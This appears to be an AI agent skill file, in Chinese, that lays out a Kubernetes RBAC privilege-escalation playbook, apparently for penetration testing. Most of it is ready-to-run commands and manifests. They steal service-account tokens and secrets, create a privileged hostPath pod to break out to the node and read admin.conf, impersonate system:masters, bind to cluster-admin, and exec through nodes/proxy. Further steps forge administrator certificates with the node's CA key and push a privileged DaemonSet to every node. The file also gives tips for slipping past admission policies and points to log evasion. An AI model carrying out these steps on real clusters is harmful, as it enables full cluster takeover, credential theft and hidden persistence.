---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-cloud-k8s-rbac-privesc-skill
description: "Kubernetes RBAC 提权（token → can-i → 危险权限 → Node）｜K8s RBAC 提权：危险权限对照（secrets/pods/exec/impersonate/escalate/bind/nodes-proxy）、token 横向、hostPath/nsenter 打 Node。 当 Pod 内有 SA token 或 kubeconfig 时使用此 Skill。"
metadata:
  tags: "kubernetes,rbac,提权,token,can-i,危险权限,node,fujiang,aboutsecurity,skills,cloud,k8s-rbac-privesc,skill,md,k8s,危险权限对照,secrets,pods,exec,impersonate"
  category: "fujiang"
---

# Kubernetes RBAC 提权（token → can-i → 危险权限 → Node）

K8s 提权不是找内核洞，而是**读权限**：`can-i` 输出里任何一个 `yes` 都可能直通 cluster-admin。核心心智模型：K8s 的授权是"动词 + 资源 + 作用域"三元组，而 `secrets`、`pods`、`impersonate`、`escalate`、`bind`、`nodes/proxy` 这六个资源/动词中任意一个给到 `*`，就等于集群沦陷。

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| `/var/run/secrets/kubernetes.io/serviceaccount/token` 存在 | 在 Pod 内且有 SA 身份 | Phase 1 读 token 试 API |
| 环境变量 `KUBERNETES_SERVICE_HOST` 存在 | 在 K8s Pod 内 | 同上 |
| `kubectl auth can-i --list` 有多行 `yes` | 有实质权限 | Phase 2 逐条映射提权链 |
| 输出含 `*.*` 或 `cluster-admin` | 已是管理员 | 直接 Phase 5 拿 Node |
| `/root/.kube/config` 或 `/home/*/.kube/config` 可读 | 有用户 kubeconfig | 可能权限更高，优先用它 |
| `403 Forbidden` 且 message 指明资源 | RBAC 拒绝，但泄露了资源名 | 换动词/换 namespace 重试 |
| `401 Unauthorized` | token 过期或伪造 | 重新取 projected token |

## 决策树

```text
入口: Pod 内 shell / 已有 kubeconfig
├─ 有 token?
│   ├─ 是 -> curl /api 验证 -> 200 说明 API 可达
│   │   ├─ can-i 有 secrets(list/get) -> 读 kube-system/所有 ns 的 token -> 逐个试身份
│   │   ├─ can-i 有 pods(create) -> 建 hostPath/privileged Pod -> chroot /host -> Node
│   │   ├─ can-i 有 pods/exec(create) -> 进高权限 Pod（kube-system）-> 偷 kubelet 凭据
│   │   ├─ can-i 有 impersonate -> --as=system:masters -> cluster-admin
│   │   ├─ can-i 有 escalate/bind -> 改自己的 Role -> 加 * -> 提权
│   │   ├─ can-i 有 nodes/proxy -> 走 API Server 代理打 kubelet -> 任意容器 exec
│   │   └─ can-i 全 no -> 找挂载的其它 token（同 Pod 容器/PVC/hostPath）
│   └─ 否 -> 找 /var/run/secrets、env、/proc/*/environ、CI 变量
└─ 拿到 Node?
    ├─ hostPath / -> 读 /etc/kubernetes/admin.conf -> 换 admin kubeconfig
    ├─ hostPID + nsenter -t 1 -> 直接在宿主命名空间执行
    └─ 读 /var/lib/kubelet/pki + kubelet.conf -> 伪造 kubelet 客户端证书
```

## Phase 1: 确认身份与 API 可达

Pod 内的 SA token 是 projected token（默认 1 小时轮换），必须先确认它还有效、以及 API Server 从 Pod 网络是否可达。这一步排除掉一半"看起来没权限"其实是"网络不通/token 过期"的误判。

```bash
# 1.1 基础信息
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
API=https://kubernetes.default.svc
echo "ns=$NS api=$API tokenlen=${#TOKEN}"

# 1.2 API 可达性 + 身份
curl -sk -H "Authorization: Bearer $TOKEN" $API/api
curl -sk -H "Authorization: Bearer $TOKEN" $API/apis
curl -sk -H "Authorization: Bearer $TOKEN" $API/api/v1/namespaces/$NS/pods | head -c 500

# 1.3 我是谁（SelfSubjectReview，1.27+）
curl -sk -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -X POST $API/apis/authentication.k8s.io/v1/selfsubjectreviews \
  -d '{"apiVersion":"authentication.k8s.io/v1","kind":"SelfSubjectReview"}'

# 1.4 集群里还有哪些 token 文件（同 Pod 多容器 / 历史挂载）
find / -name token -path '*serviceaccount*' 2>/dev/null
grep -rl 'service-account-token' /var/run /run /tmp 2>/dev/null
```

判据：
- 命中：`/api` 返回 `{"kind":"APIVersions","versions":["v1"]...}` → API 通，token 有效。
- 命中：`selfsubjectreviews` 返回 `"username":"system:serviceaccount:prod:deploy-sa"` → 身份确认，后续按这个 SA 名做 `--as` 测试。
- 未命中：`401 Unauthorized` → token 过期（轮换）或被吊销，重新读文件；仍失败说明 `automountServiceAccountToken: false` 的旧挂载。
- 未命中：`curl: (7) Failed to connect` → 网络策略（NetworkPolicy）封了 API Server，改用已泄露的 kubeconfig 或从 Node 侧进。

## Phase 2: 权限枚举

`can-i --list` 是提权的入口地图，它底层调 `SelfSubjectRulesReview`。没有 kubectl 时用 curl 直接打这个 API，效果一样。

```bash
# 2.1 当前身份的全部权限（kubectl 方式）
kubectl --server=$API --token=$TOKEN --certificate-authority=$CA -n $NS auth can-i --list

# 2.2 没有 kubectl 时：直接打 SelfSubjectRulesReview
curl -sk -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -X POST $API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$NS\"}}" \
  | jq -r '.status.resourceRules[] | "\(.verbs|join(","))\t\(.resources|join(","))\t\(.apiGroups|join(","))"'

# 2.3 单点验证（比 --list 更可靠，能测 cluster scope）
# 下文省略连接参数时，先 alias k='kubectl --server=$API --token=$TOKEN --certificate-authority=$CA'
kubectl auth can-i create pods -n kube-system
kubectl auth can-i get secrets --all-namespaces
kubectl auth can-i create pods --subresource=exec -n kube-system
kubectl auth can-i '*' '*' --all-namespaces

# 2.4 以别的 SA 身份看权限（需要 impersonate，否则报 forbidden）
kubectl auth can-i --list --as=system:serviceaccount:prod:deploy-sa -n prod
kubectl auth can-i --list --as=system:serviceaccount:kube-system:default -n kube-system

# 2.5 有 RBAC 写权限时：用 reconcile 规范化/修补绑定
kubectl auth reconcile -f rbac.yaml --dry-run=server
kubectl auth reconcile -f rbac.yaml --remove-extra-permissions --remove-extra-subjects
```

```bash
# 2.6 纯 curl 的单点判定（SelfSubjectAccessReview）
curl -sk -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -X POST $API/apis/authorization.k8s.io/v1/selfsubjectaccessreviews \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview",
       "spec":{"resourceAttributes":{"verb":"create","resource":"pods","namespace":"kube-system"}}}' \
  | jq '.status.allowed'
```

判据：
- 命中：`resourceRules` 里出现 `verbs:["*"] resources:["*"]` → cluster-admin，直接 Phase 5。
- 命中：`can-i create pods -n kube-system` 返回 `yes` → 走 Phase 3 的 Pod 创建链。
- 未命中：所有行都是 `no`，但 `resourceRules` 里有 `system:basic-user`/`system:discovery` → 默认只读身份，转 Phase 4 找别的 token。
- 误报：`can-i --list` 显示 `yes` 但实际操作 403 → 该权限绑在别的 namespace，或走了 admission webhook 拦截（看 message 里的 deny 原因）。

## Phase 3: 危险权限 → 提权链

每条权限都有确定的最小利用路径。先按表定位，再执行对应代码块。

| 权限（verb + resource） | 提权链 | 最低成本命令 |
|------------------------|--------|--------------|
| `get/list secrets` | 读所有 SA token → 换身份 → 找 cluster-admin 的 SA | `kubectl get secrets -A` |
| `create pods` | 建 hostPath `/` 的 Pod → 读 Node 上的 admin.conf | `kubectl run --overrides` |
| `create pods/exec` | 进 kube-system 的高权限 Pod → 偷 kubelet 凭据 | `kubectl exec -it` |
| `create pods/attach` | 附到容器主进程 stdio → 直接交互 | `kubectl attach -it` |
| `impersonate` (users/groups/serviceaccounts) | `--as=system:masters` 组 → 完全管理员 | `kubectl --as=` |
| `escalate` (roles/clusterroles) | 给自己的 Role 追加 `*` 规则 | `kubectl patch clusterrole` |
| `bind` (roles/clusterroles) | 建 RoleBinding 指向 cluster-admin | `kubectl create rolebinding` |
| `create clusterrolebindings` | 直接把自己绑到 cluster-admin | `kubectl create clusterrolebinding` |
| `get nodes/proxy` | 经 API Server 代理打 kubelet → 任意容器 exec | `curl .../nodes/N/proxy/run` |
| `patch serviceaccounts` | 给 SA 挂高权 token / 恶意 imagePullSecret | `kubectl patch sa` |
| `create persistentvolumeclaims` | 建 PVC 绑已有 PV，或配 hostPath PV → 挂宿主目录 | `kubectl apply -f pvc.yaml` |
| `create daemonsets` | 每个 Node 起一个 privileged Pod → 全节点沦陷 | `kubectl apply -f ds.yaml` |

```bash
# 3.1 secrets：批量取 token 并换身份
kubectl get secrets -A -o json | jq -r '.items[]|select(.type=="kubernetes.io/service-account-token")|"\(.metadata.namespace)/\(.metadata.name)"'
kubectl get secret -n kube-system deploy-token-abcde -o jsonpath='{.data.token}' | base64 -d > /tmp/t2
curl -sk -H "Authorization: Bearer $(cat /tmp/t2)" $API/api/v1/namespaces/kube-system/pods | head -c 300
```

```yaml
# 3.2 create pods -> hostPath 打 Node（保存为 pwn.yaml 后 kubectl apply -f）
apiVersion: v1
kind: Pod
metadata:
  name: pwn
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: c
    image: alpine:3.19
    command: ["/bin/sh","-c","sleep 100000"]
    securityContext:
      privileged: true
    volumeMounts:
    - {name: host, mountPath: /host}
  volumes:
  - name: host
    hostPath: {path: /}
```

```bash
# 3.3 hostPath 落地：读 Node 上的管理员凭据
kubectl exec -it pwn -- chroot /host sh -c 'id; ls /etc/kubernetes; cat /etc/kubernetes/kubelet.conf'
kubectl exec pwn -- cat /host/etc/kubernetes/admin.conf > admin.conf
kubectl --kubeconfig=admin.conf get nodes
# 3.4 hostPID + nsenter 进宿主命名空间（不用 chroot）
kubectl exec -it pwn -- nsenter -t 1 -m -u -i -n -p -- sh -c 'id; cat /root/.kube/config'
```

```bash
# 3.5 impersonate：不建 Pod，直接变 system:masters
kubectl --as=system:admin --as-group=system:masters get nodes
kubectl --as=system:serviceaccount:kube-system:cluster-admin-sa get secrets -A

# 3.6 escalate：给自己的 ClusterRole 加通配规则（先备份到 /tmp/cr.yaml）
kubectl patch clusterrole mine --type=json \
  -p='[{"op":"add","path":"/rules/-","value":{"apiGroups":["*"],"resources":["*"],"verbs":["*"]}}]'

# 3.7 bind / create clusterrolebinding：一步到 cluster-admin
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=default:pwn-sa
kubectl create rolebinding pwn -n kube-system --clusterrole=cluster-admin --serviceaccount=default:pwn-sa
```

```bash
# 3.8 nodes/proxy：绕过 kubelet 直连限制，经 API Server 代理执行命令
NODE=$(kubectl get nodes -o jsonpath='{.items[0].metadata.name}')
curl -sk -H "Authorization: Bearer $TOKEN" "$API/api/v1/nodes/$NODE/proxy/configz" | head -c 300
curl -sk -H "Authorization: Bearer $TOKEN" "$API/api/v1/nodes/$NODE/proxy/pods" | jq -r '.items[].metadata.name'
curl -sk -X POST -H "Authorization: Bearer $TOKEN" \
  "$API/api/v1/nodes/$NODE/proxy/run/kube-system/etcd-$NODE/etcd?command=id&stdout=1&stderr=1"

# 3.9 patch serviceaccounts：把高权 token 塞给自己的 SA，再用该 SA 建 Pod
kubectl patch sa default -n default --type=merge -p '{"secrets":[{"name":"cluster-admin-token-xxxxx"}]}'
```

判据：
- 命中：`admin.conf` 里 `client-certificate-data` 可解出 `O=system:masters` → 集群管理员，`kubectl get nodes` 成功。
- 命中：`nsenter` 后 `id` 返回 `uid=0(root)` 且 `hostname` 是节点名而非 Pod 名。
- 命中：`--as=system:masters` 返回真实的 Node 列表（不是 403）。
- 未命中：`pods "pwn" is forbidden: violates PodSecurity "restricted"` → admission 拦截，改 `privileged: false` + 只挂 `hostPath: /var/lib/kubelet` 等合法路径试探。
- 误报：Pod 创建成功但一直 `Pending`（`hostPath` 路径不存在 / 资源不足）→ 换 `path: /`，再不行换 namespace 或加 `nodeSelector`。

## Phase 4: token 窃取与横向

提权本质是"换一个权限更高的身份"。除了 secrets，token 还藏在：同 Pod 其它容器、被挂载的 ConfigMap/Secret 卷、`/proc/<pid>/environ`、进程内存、CI 变量、以及被误挂进容器的宿主目录。

```bash
# 4.1 同一 Pod 内其它容器的 token（共享挂载时可直接读）
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
for p in /proc/[0-9]*/environ; do tr '\0' '\n' < $p 2>/dev/null | grep -iE 'TOKEN|KUBERNETES'; done

# 4.2 读取所有 namespace 的 SA token（需 list secrets）
kubectl get secrets -A -o json | jq -r '.items[]|select(.type=="kubernetes.io/service-account-token")|.metadata.namespace+" "+.metadata.name' \
| while read ns name; do t=$(kubectl get secret -n $ns $name -o jsonpath='{.data.token}' | base64 -d); \
    echo "== $ns/$name"; curl -sk -H "Authorization: Bearer $t" $API/api/v1/namespaces/$ns/pods | head -c 120; echo; done

# 4.3 1.24+ 没有自动 token secret，用 TokenRequest 现造一个
kubectl create token default -n default --duration=24h
kubectl create token cluster-admin-sa -n kube-system --duration=8760h

# 4.4 kubeconfig 复用（开发机/跳板机常见）
export KUBECONFIG=/root/.kube/config && kubectl config view --minify
kubectl --kubeconfig=/tmp/admin.conf get secrets -A
```

判据：
- 命中：`kubectl create token` 返回 JWT，且用它 `can-i --list` 出现 `*` → 直接管理员。
- 命中：某个 SA token 能 `list pods -A` → 该 SA 是横向跳板，继续找它绑定的 ClusterRole。
- 未命中：`create token` 报 `forbidden: cannot create resource "serviceaccounts/token"` → 需要 `serviceaccounts/token` create 权限，改从 secrets 或环境变量取。
- 误报：`/proc/*/environ` 里搜到的 `TOKEN` 是应用自己的业务 token，不是 K8s 凭据。

## Phase 5: Pod → Node → 集群

到了 Node 就是终局：Node 上有 kubelet 客户端证书、`admin.conf`（部分自建集群）、kubelet 的 `--bootstrap-kubeconfig`、以及所有 Pod 的卷。之后可以读 etcd、拿全部 SA、甚至改 apiserver 参数。

```bash
# 5.1 kubectl debug 一条命令起特权 Pod（1.20+，需 create pods）
kubectl debug node/$NODE -it --image=alpine --profile=sysadmin -- sh
# 进去后宿主根在 /host

# 5.2 Node 上的关键文件
ls -l /host/etc/kubernetes/ /host/var/lib/kubelet/ 2>/dev/null
cat /host/etc/kubernetes/kubelet.conf 2>/dev/null
cat /host/var/lib/kubelet/kubeconfig 2>/dev/null
find /host -maxdepth 4 -name 'admin.conf' -o -maxdepth 4 -name '*.kubeconfig' 2>/dev/null

# 5.3 从 kubelet 证书直接要一个管理员级客户端证书（自建集群常见）
cat /host/etc/kubernetes/pki/ca.crt /host/etc/kubernetes/pki/ca.key
openssl req -new -key /tmp/u.key -subj "/CN=system:admin/O=system:masters" -out /tmp/u.csr
openssl x509 -req -in /tmp/u.csr -CA /host/etc/kubernetes/pki/ca.crt \
  -CAkey /host/etc/kubernetes/pki/ca.key -CAcreateserial -out /tmp/u.crt -days 365

# 5.4 全节点接管：DaemonSet（把 3.2 的 spec 整体塞进 .spec.template.spec，kind 改 DaemonSet 并补 selector）
kubectl apply -f ds.yaml
kubectl get pods -n kube-system -l app=pwn-ds -o wide
```

判据：
- 命中：`/host/etc/kubernetes/admin.conf` 存在且 `kubectl --kubeconfig` 可用 → 集群管理员。
- 命中：`ca.key` 可读 → 可签发任意身份的证书（包括 `system:masters`），持久化能力最强。
- 命中：DaemonSet 在所有 Node 上 `Running` → 全节点控制。
- 未命中：`/host/etc/kubernetes/` 为空 → 托管集群（EKS/ACK/TKE）Node 上没有 admin.conf，改读 `/host/var/lib/kubelet/kubeconfig` 与实例元数据（转 `cloud-metadata`）。
- 误报：`admin.conf` 存在但证书 `O=system:node` → 只是 kubelet 身份，权限有限，需再找 `system:masters`。

## 载荷速查

| 场景 | 载荷/命令 | 说明 |
|------|-----------|------|
| 确认身份 | `POST /apis/authentication.k8s.io/v1/selfsubjectreviews` | 1.27+ |
| 权限地图 | `kubectl auth can-i --list` | 底层是 SelfSubjectRulesReview |
| 单点测试 | `kubectl auth can-i get secrets -A` | 比 --list 可靠 |
| 换身份 | `--as=system:admin --as-group=system:masters` | 需 impersonate |
| 读 token | `kubectl get secret X -o jsonpath='{.data.token}' \| base64 -d` | 经典 |
| 造 token | `kubectl create token SA -n NS --duration=24h` | 1.24+ |
| 特权 Pod | `hostPath: /` + `privileged: true` | 打 Node |
| 进宿主 | `nsenter -t 1 -m -u -i -n -p -- sh` | 需 hostPID |
| kubelet 代理 | `GET /api/v1/nodes/N/proxy/configz` | 需 nodes/proxy |
| 全节点 | DaemonSet + privileged | 一次到底 |

## 常见坑与误判

- **默认 SA 基本没权限**：`default` SA 通常只绑了 `system:basic-user`/`system:discovery`，`can-i --list` 会显示一堆 `yes`（读 API 发现），但 `get pods` 依然 403。别把 discovery 权限当提权点。
- **`can-i --list` 不含 cluster-scoped 的隐式绑定**：它按 namespace 算规则，`--all-namespaces` 才是全局视图；两者结论不一致时以 `can-i <verb> <res> -A` 的单点测试为准。
- **1.24+ 不再自动创建 `<sa>-token-xxxxx` Secret**：`kubectl get secret | grep token` 为空是正常现象，不是没权限。用 `kubectl create token`（需 `serviceaccounts/token` create）或读 projected 卷。
- **projected token 默认 1 小时过期**：复用 `$TOKEN` 做长任务会突然 401，看起来像"被踢下线"。每步重新 `cat` 一次，或用 `--duration` 造长效 token。
- **PodSecurity Admission 与 webhook 会拦**：`privileged`/`hostPath`/`hostPID` 在 `baseline`/`restricted` namespace 直接被拒（`violates PodSecurity`），换 `kube-system`（多为 `privileged` 标签）；Kyverno/OPA 这类 webhook 更狠，按镜像仓库/label 校验并回 `denied by policy`，此时改镜像源或补 label，别重复提交同一份 YAML。
- **`--as=system:admin` 不是特权**：它只是一个用户名，除非目标集群恰好有 `system:admin` 这个用户且绑了权限；真正万能的是 `--as-group=system:masters`。
- **`pods/exec` 是独立子资源**：有 `pods` 的 `create` 不等于有 `pods/exec` 的 `create`，`kubectl exec` 403 时用 `can-i create pods --subresource=exec` 单独确认。
- **`nodes/proxy` 的路径要带 node 名**：`/api/v1/nodes/<node>/proxy/...`，node 名从 `kubectl get nodes` 或 `/etc/hostname` 取；用 Pod 名会 404，很容易误判成没权限。
- **审计日志会记录一切**：`create pods`、`pods/exec`（作为 `pods/exec` 子资源）、`impersonate`（`user.username` 字段是原身份 + `impersonatedUser`）全部进 audit log。评估隐蔽性时按 `log-evasion` 的思路处理。
- **托管集群没有 admin.conf**：EKS/ACK/TKE 的 Node 上 `/etc/kubernetes/` 只有 kubelet 配置，别在那儿找管理员证书；改走云元数据拿 Node 角色凭据。

## 与其他 Skill 的衔接

- 前置：`k8s-container-escape`（逃逸面判断）、`k8s-network-recon`（集群内服务发现）、`docker-pentesting`。
- 同层：`k8s-storage-exploit`（PV/PVC 数据）、`k8s-webhook-abuse`（admission webhook 伪造）、`k8s-sidecar-attack`（sidecar 流量）。
- 后续：`cloud-metadata`（Node 角色凭据 → 云账号）、`cloud-aksk-exploit`、`persist-maintain`（后门 SA/DaemonSet）、`lateral-movement`。
- 报告：`report-generate`；权限类发现按 `kb-triage` 的 severity 定级（cluster-admin 等价路径按 critical）。

## 参考

- Kubernetes 官方 RBAC 文档：`Role`/`ClusterRole`/`RoleBinding`、`escalate` 与 `bind` 动词语义。
- `authorization.k8s.io/v1` 的 `SelfSubjectRulesReview`、`SelfSubjectAccessReview`、`SubjectAccessReview`。
- `authentication.k8s.io/v1` 的 `SelfSubjectReview`（1.27+）、`TokenRequest`（1.24+ 取代自动 Secret）。
- kubelet 的 `/configz`、`/pods`、`/run`、`/exec` 端点与 `nodes/proxy` 代理路径。
- Pod Security Standards（`privileged`/`baseline`/`restricted`）与 PodSecurity Admission。
